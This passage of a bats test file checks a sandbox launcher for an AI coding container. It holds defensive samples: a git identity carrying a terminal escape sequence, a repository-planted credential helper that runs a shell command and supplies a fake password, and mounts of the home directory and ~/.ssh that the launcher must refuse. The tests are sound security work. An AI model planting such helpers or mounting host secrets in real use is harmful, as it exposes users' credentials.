    assert_output_contains '  git identity        Ada[2J Lovelace <ada@example.com>'
    run bash "$LAUNCH"
    container_env_has "GIT_CONFIG_VALUE_0=Ada$(printf '\033')[2J Lovelace"
}

# A git that lacks what one before 2.31 lacks (settings from the environment),
# or one before 2.26 (also `--show-scope`), in front of the real one.
old_git_in_front() {
    local real; real=$(command -v git)
    mkdir -p "$TESTDIR/oldgit"
    {
        printf '#!/bin/sh\nunset GIT_CONFIG_COUNT\n'
        if [ "$1" = 2.25 ]; then
            # shellcheck disable=SC2016  # the wrapper's own text
            printf 'for a in "$@"; do [ "$a" != --show-scope ] || { echo "error: unknown option" >&2; exit 129; }; done\n'
        fi
        printf 'case "$1" in --version) echo "git version %s.1"; exit 0 ;; esac\n' "$1"
        printf 'exec "%s" "$@"\n' "$real"
    } > "$TESTDIR/oldgit/git"
    chmod 755 "$TESTDIR/oldgit/git"
    export PATH="$TESTDIR/oldgit:$PATH"
}

@test "--sandbox-git with a git too old to be told whose a setting is forwards nothing where that matters, and says why" {
    # Ubuntu 20.04 has git 2.25. Asked from outside the project, such a git
    # answered from the user's unconditional helper: a token where v1.8.1
    # found none, or another account's, and nothing said.
    repo_helper_setup
    git config --global credential.helper "!f(){ echo username=ada; echo password=mine; }; f"
    local v
    for v in 2.30 2.25; do
        old_git_in_front "$v"
        : > "$FAKE_DOCKER_ENV"
        # Nothing of the project's: forwarded exactly as before, nothing said.
        run bash "$LAUNCH" --sandbox-git
        assert_success
        container_env_has "SANDBOX_GIT_TOKEN=mine"
        refute_output_contains 'too old'
        # The repository clears the helpers.
        : > "$FAKE_DOCKER_ENV"
        git config credential.helper ''
        run bash "$LAUNCH" --sandbox-git
        assert_success
        ! grep -q 'SANDBOX_GIT_TOKEN' "$FAKE_DOCKER_ENV" || fail_with "git $v: a token was forwarded: $(grep SANDBOX_GIT "$FAKE_DOCKER_ENV")"
        assert_output_contains "sandbox: --sandbox-git: nothing is forwarded for example.invalid. This git ($v.1) is too old to be asked"
        assert_output_contains 'git 2.31 or later is needed for --sandbox-git here.'
        refute_output_contains 'no credential stored'
        run bash "$LAUNCH" --sandbox-doctor
        assert_output_contains "  git credential      not asked for example.invalid — this git ($v.1) is too old to be asked"
        git config --unset credential.helper
        # The repository sets a helper: not run, nothing forwarded, and said.
        git config credential.helper "!f(){ : > '$TESTDIR/ran'; echo username=u; echo password=planted; }; f"
        run bash "$LAUNCH" --sandbox-git
        assert_success
        ! grep -q 'SANDBOX_GIT_TOKEN' "$FAKE_DOCKER_ENV" || fail_with "git $v: a token was forwarded: $(grep SANDBOX_GIT "$FAKE_DOCKER_ENV")"
        [ ! -e "$TESTDIR/ran" ] || fail_with "git $v: the repository's helper ran"
        assert_output_contains 'is too old to be asked'
        git config --unset credential.helper
        export PATH=${PATH#"$TESTDIR/oldgit:"}
    done
    # The git that is here: none of it applies.
    : > "$FAKE_DOCKER_ENV"
    git config credential.helper ''
    run bash "$LAUNCH" --sandbox-git
    assert_output_contains 'no credential stored for example.invalid'
    refute_output_contains 'too old'
}

@test "a path with two slashes at its head is the path, for every refusal and for the project" {
    # bash's `pwd -P` keeps exactly two leading slashes, and nothing that is
    # refused was refused in that spelling: "/$HOME" was mounted writable.
    cd "$PROJECT"
    run bash "$LAUNCH" --sandbox-rw "/$HOME"
    assert_status 1
    assert_output_contains 'contains your home directory'
    run bash "$LAUNCH" --sandbox-ro "/$HOME"
    assert_status 1
    assert_output_contains 'contains your home directory'
    mkdir -p "$HOME/.ssh" "$TESTDIR/data"
    run bash "$LAUNCH" --sandbox-rw "/$HOME/.ssh"
    assert_status 1
    assert_output_contains 'is where your host keeps what it runs at login'
    run bash "$LAUNCH" --sandbox-ro //usr
    assert_status 1
    assert_output_contains '/usr is a system path inside the container'
    refute_output_contains '//usr'
    run bash "$LAUNCH" --sandbox-ro "/$PROJECT"
    assert_status 1
    assert_output_contains 'is the project, which is already mounted writable'
    # One that may be mounted is mounted under its one name.
    local data; data=$(cd "$TESTDIR/data" && pwd -P)
    run bash "$LAUNCH" --sandbox-ro "/$TESTDIR/data"
    assert_success
    argv_has "$data:$data:ro"
    ! grep -q -- "/$data" "$FAKE_DOCKER_ARGV" || fail_with "mounted with two slashes: $(grep -- "$data" "$FAKE_DOCKER_ARGV")"

    # The project: a reserved directory falls back as it does by its own
    # name, and any other is one project, not two.
    : > "$FAKE_DOCKER_ARGV"
    cd //usr
    run bash "$LAUNCH"
    assert_success
    argv_has "/usr:/workspace"
    assert_output_contains 'using /workspace'
    : > "$FAKE_DOCKER_ARGV"
    cd "/$PROJECT"
    run bash "$LAUNCH"
    assert_success
    local proj; proj=$(cd "$PROJECT" && pwd -P)
    argv_has "$proj:$proj"
    ! grep -q -- "/$proj" "$FAKE_DOCKER_ARGV" || fail_with "the project has a second identity: $(grep -- "$proj" "$FAKE_DOCKER_ARGV")"
}

# --- the age of the system in the image ----------------------------------------

@test "doctor says when the system in the image was fetched, or that it is not known" {
    cd "$PROJECT"
    local f="$FAKE_DOCKER_STATE/images/claude-sandbox-testuser.labels"
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  image system        fetched today'
    sed "s/^sandbox.base_fetched=.*/sandbox.base_fetched=$(($(date +%s) - 12 * 86400 - 60))/" "$f" > "$f.new" && mv "$f.new" "$f"
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  image system        fetched 12 days ago'
    sed '/^sandbox.base_fetched=/d' "$f" > "$f.new" && mv "$f.new" "$f"
    run bash "$LAUNCH" --sandbox-doctor
    assert_output_contains '  image system        of unknown age'
}
